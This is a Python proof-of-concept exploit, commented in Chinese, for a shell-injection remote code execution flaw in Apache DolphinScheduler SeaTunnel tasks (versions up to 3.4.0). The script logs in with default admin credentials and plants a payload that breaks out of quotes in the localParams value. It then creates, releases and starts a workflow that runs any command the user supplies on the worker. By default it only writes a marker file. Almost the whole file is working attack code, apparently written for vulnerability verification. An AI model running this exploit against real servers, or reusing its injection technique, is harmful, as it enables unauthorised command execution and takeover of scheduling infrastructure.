#!/usr/bin/env python3
"""
Apache DolphinScheduler SeaTunnel Task RCE PoC (Vuln #2)
漏洞点: -i 参数 (localParams) Shell 注入
影响版本: <= 3.4.0
"""

import argparse
import json
import time
import sys
import subprocess
import http.client
from urllib.parse import urlparse

class DolphinSchedulerPoC:
    def __init__(self, target: str, username: str, password: str):
        self.target = target.rstrip('/')
        self.username = username
        self.password = password
        self.session_id = None
        self.project_code = None
        self.workflow_code = None
        self.parsed = urlparse(self.target)
        self.host = self.parsed.hostname
        self.port = self.parsed.port or (443 if self.parsed.scheme == 'https' else 80)
        self.use_https = self.parsed.scheme == 'https'

    def log(self, level: str, msg: str):
        colors = {
            'INFO': '\033[1;33m',
            'SUCCESS': '\033[0;32m',
            'ERROR': '\033[0;31m',
            'RESET': '\033[0m'
        }
        color = colors.get(level, '')
        reset = colors['RESET']
        prefix = {'INFO': '[*]', 'SUCCESS': '[+]', 'ERROR': '[-]'}.get(level, '[*]')
        print(f"{color}{prefix} {msg}{reset}")

    def is_success(self, result: dict) -> bool:
        return result.get('success') is True or result.get('code') == 0 or result.get('status') == 'SUCCESS'

    def request(self, method: str, path: str, data: dict = None) -> dict:
        if self.use_https:
            conn = http.client.HTTPSConnection(self.host, self.port, timeout=15)
        else:
            conn = http.client.HTTPConnection(self.host, self.port, timeout=15)
        
        # 修复登录失败的关键：添加 Origin 和 Referer
        headers = {
            'Content-Type': 'application/x-www-form-urlencoded',
            'Accept': 'application/json',
            'User-Agent': 'Mozilla/5.0 (compatible; DolphinScheduler-PoC/1.0)',
            'Origin': self.target,
            'Referer': f"{self.target}/dolphinscheduler/ui/"
        }
        if self.session_id:
            headers['sessionId'] = self.session_id
        
        body = None
        if data:
            # 手动处理 body 编码，确保特殊字符被正确传输
            import urllib.parse
            body = urllib.parse.urlencode(data)
        
        full_path = f"{self.parsed.path}{path}" if self.parsed.path and self.parsed.path != '/' else path
        
        try:
            conn.request(method, full_path, body, headers)
            resp = conn.getresponse()
            
            # 自动处理 Cookie (SessionID)
            set_cookie = resp.getheader('Set-Cookie')
            if set_cookie and 'sessionId=' in set_cookie:
                for part in set_cookie.split(';'):
                    if 'sessionId=' in part:
                        self.session_id = part.split('=')[1].strip()
                        break
            
            response_text = resp.read().decode('utf-8')
            conn.close()
            return json.loads(response_text)
        except Exception as e:
            self.log('ERROR', f"请求异常 [{method} {path}]: {e}")
            return {}

    def login(self) -> bool:
        self.log('INFO', '登录 DolphinScheduler...')
        
        try:
            # 包含 ssoLoginUrl 以匹配完整参数
            result = self.request('POST', '/dolphinscheduler/login', {
                'userName': self.username,
                'userPassword': self.password,
                'ssoLoginUrl': ''
            })
            
            if self.is_success(result):
                # 优先从 data 中获取 sessionId
                if not self.session_id:
                    self.session_id = result.get('data', {}).get('sessionId')
                self.log('SUCCESS', f'登录成功! SessionId: {self.session_id}')
                return True
            else:
                self.log('ERROR', f"登录失败: {result.get('msg', 'Unknown error')}")
                return False
        except Exception as e:
            self.log('ERROR', f'登录异常: {e}')
            return False

    def get_or_create_project(self) -> bool:
        self.log('INFO', '获取项目列表...')
        
        try:
            result = self.request('GET', '/dolphinscheduler/projects')
            if self.is_success(result) and result.get('data', {}).get('totalList'):
                projects = result['data']['totalList']
                self.project_code = projects[0].get('code')
                self.log('SUCCESS', f'找到现有项目 Code: {self.project_code}')
                return True
        except Exception as e:
            self.log('INFO', f'获取项目列表异常: {e}')

        self.log('INFO', '未找到项目，尝试创建新项目...')
        
        try:
            result = self.request('POST', '/dolphinscheduler/projects', {
                'projectName': f'poc_vuln2_{int(time.time())}',
                'description': 'PoC Test Project'
            })
            if self.is_success(result):
                data = result.get('data')
                self.project_code = data.get('code') if isinstance(data, dict) else data
                self.log('SUCCESS', f'创建项目成功! Code: {self.project_code}')
                return True
            else:
                self.log('ERROR', f"创建项目失败: {result.get('msg', 'Unknown error')}")
                return False
        except Exception as e:
            self.log('ERROR', f'创建项目异常: {e}')
            return False

    def create_malicious_workflow(self, command: str) -> bool:
        self.log('INFO', '创建恶意工作流 (利用点: localParams)...')
        
        task_code = int(time.time() * 1000)
        workflow_name = f'poc_vuln2_exploit_{int(time.time())}'
        
        # 漏洞核心：构造恶意 value 来闭合单引号
        # Java代码逻辑: String.format("%s='%s'", k, v)
        # 我们的 payload: '; command; #
        # 结果: key=''; command; #''
        injection_payload = f"'; {command}; #"
        
        task_definition = [{
            'code': task_code,
            'name': 'poc_task_vuln2',
            'taskType': 'SEATUNNEL',
            'taskParams': {
                'rawScript': 'env { job.mode = "BATCH" }', # 最小化配置
                'startupScript': 'seatunnel.sh',           # 看起来正常的启动脚本
                'useCustom': True,
                'deployMode': 'local',
                'localParams': [
                    {
                        "prop": "pwn_param",
                        "direct": "IN",
                        "type": "VARCHAR",
                        "value": injection_payload  # <--- 注入点
                    }
                ],
                'resourceList': []
            },
            'workerGroup': 'default',
            'taskExecuteType': 'BATCH',
            'delayTime': '0',
            'failRetryInterval': '1',
            'failRetryTimes': '0',
            'flag': 'YES',
            'taskPriority': 'MEDIUM',
            'timeout': 0,
            'timeoutFlag': 'CLOSE',
            'cpuQuota': 1,
            'memoryMax': 1,
            'environmentCode': -1
        }]
        
        task_relation = [{
            'name': '',
            'preTaskCode': 0,
            'preTaskVersion': 0,
            'postTaskCode': task_code,
            'postTaskVersion': 1,
            'conditionType': 'NONE',
            'conditionParams': {}
        }]
        
        locations = [{'taskCode': task_code, 'x': 200, 'y': 200}]
        
        try:
            result = self.request('POST', f'/dolphinscheduler/projects/{self.project_code}/workflow-definition', {
                'taskDefinitionJson': json.dumps(task_definition),
                'taskRelationJson': json.dumps(task_relation),
                'locations': json.dumps(locations),
                'name': workflow_name,
                'executionType': 'PARALLEL',
                'description': 'Vuln2 PoC',
                'globalParams': '[]',
                'timeout': '0',
                'releaseState': 'OFFLINE'
            })
            
            if self.is_success(result):
                data = result.get('data')
                self.workflow_code = data.get('code') if isinstance(data, dict) else data
                self.log('SUCCESS', f'工作流创建成功! Code: {self.workflow_code}')
                return True
            else:
                self.log('ERROR', f"创建工作流失败: {result.get('msg', 'Unknown error')}")
                return False
        except Exception as e:
            self.log('ERROR', f'创建工作流异常: {e}')
            return False

    def release_workflow(self) -> bool:
        self.log('INFO', '上线工作流...')
        try:
            result = self.request('POST', f'/dolphinscheduler/projects/{self.project_code}/workflow-definition/{self.workflow_code}/release', {
                'name': '',
                'releaseState': 'ONLINE'
            })
            if self.is_success(result):
                self.log('SUCCESS', '工作流已上线')
                return True
            # 某些版本如果已经上线会报错，但可以继续
            self.log('INFO', f"上线响应 (可能已上线): {result.get('msg')}")
            return True
        except Exception as e:
            self.log('INFO', f'上线异常: {e}')
            return True

    def start_workflow(self) -> bool:
        self.log('INFO', '启动工作流...')
        
        schedule_time = {
            'complementStartDate': time.strftime('%Y-%m-%d 00:00:00'),
            'complementEndDate': time.strftime('%Y-%m-%d 00:00:00')
        }
        
        try:
            result = self.request('POST', f'/dolphinscheduler/projects/{self.project_code}/executors/start-workflow-instance', {
                'workflowDefinitionCode': str(self.workflow_code),
                'failureStrategy': 'CONTINUE',
                'warningType': 'NONE',
                'execType': 'START_PROCESS',
                'runMode': 'RUN_MODE_SERIAL',
                'workflowInstancePriority': 'MEDIUM',
                'workerGroup': 'default',
                'tenantCode': 'default',
                'dryRun': '0',
                'version': '1',
                'scheduleTime': json.dumps(schedule_time)
            })
            if self.is_success(result):
                self.log('SUCCESS', '工作流已启动')
                return True
            else:
                self.log('INFO', f"启动响应: {result.get('msg', 'Unknown error')}")
                return True
        except Exception as e:
            self.log('INFO', f'启动异常: {e}')
            return True

    def run(self, command: str, wait_time: int = 10) -> bool:
        self.log('INFO', '=' * 60)
        self.log('INFO', 'DolphinScheduler SeaTunnel RCE PoC (Vuln #2: -i Injection)')
        self.log('INFO', '=' * 60)
        print()
        
        if not self.login():
            return False
        
        if not self.get_or_create_project():
            return False
        
        if not self.create_malicious_workflow(command):
            return False
        
        if not self.release_workflow():
            return False
        
        if not self.start_workflow():
            return False
        
        print()
        self.log('INFO', f'等待任务执行 ({wait_time}秒)...')
        time.sleep(wait_time)
        return True

def log(level: str, msg: str):
    colors = {
        'INFO': '\033[1;33m',
        'SUCCESS': '\033[0;32m',
        'ERROR': '\033[0;31m',
        'RESET': '\033[0m'
    }
    color = colors.get(level, '')
    reset = colors['RESET']
    prefix = {'INFO': '[*]', 'SUCCESS': '[+]', 'ERROR': '[-]'}.get(level, '[*]')
    print(f"{color}{prefix} {msg}{reset}")

def main():
    parser = argparse.ArgumentParser(
        description='Apache DolphinScheduler SeaTunnel -i Parameter RCE PoC',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  python3 poc_vuln2.py --target http://127.0.0.1:12345
  python3 poc_vuln2.py --cmd "echo hacked > /tmp/vuln2_success"
        '''
    )
    parser.add_argument('--target', '-t', default='http://127.0.0.1:12345',
                        help='DolphinScheduler target URL')
    parser.add_argument('--username', '-u', default='admin',
                        help='Username')
    parser.add_argument('--password', '-p', default='dolphinscheduler123',
                        help='Password')
    parser.add_argument('--cmd', '-c', default=None,
                        help='Command to execute')
    parser.add_argument('--wait', '-w', type=int, default=10,
                        help='Wait time in seconds')
    parser.add_argument('--no-verify', action='store_true',
                        help='Skip local Docker verification')
    
    args = parser.parse_args()
    
    # 定义验证文件和命令
    marker_file = f'/tmp/vuln2_pwned_{int(time.time())}'
    if args.cmd:
        command = args.cmd
    else:
        command = f"touch {marker_file}; echo 'RCE_VIA_PARAM_INJECTION' > {marker_file}"
    
    poc = DolphinSchedulerPoC(
        target=args.target,
        username=args.username,
        password=args.password
    )
    
    success = poc.run(command=command, wait_time=args.wait)
    
    # 本地 Docker 验证逻辑
    if success and not args.no_verify and not args.cmd:
        print()
        log('INFO', '正在验证 RCE 结果 (Docker exec)...')
        try:
            # 检查文件是否存在
            check_proc = subprocess.run(
                ['docker', 'exec', 'dolphinscheduler-worker', 'ls', marker_file],
                capture_output=True, text=True, timeout=10
            )
            
            if check_proc.returncode == 0:
                log('ERROR', '=' * 50)
                log('ERROR', '漏洞验证成功! (VULN #2 CONFIRMED)')
                log('ERROR', '=' * 50)
                print(f'成功在 Worker 容器中创建文件: {marker_file}')
                
                # 读取内容
                cat_proc = subprocess.run(
                    ['docker', 'exec', 'dolphinscheduler-worker', 'cat', marker_file],
                    capture_output=True, text=True, timeout=10
                )
                print(f"文件内容: {cat_proc.stdout.strip()}")
            else:
                log('INFO', '未检测到标记文件，可能利用失败或 Worker 不在本地 Docker 中。')
        except Exception as e:
            log('INFO', f'验证步骤跳过 (Docker不可用或报错): {e}')

    print()
    log('INFO', 'PoC 执行结束')

if __name__ == '__main__':
    main()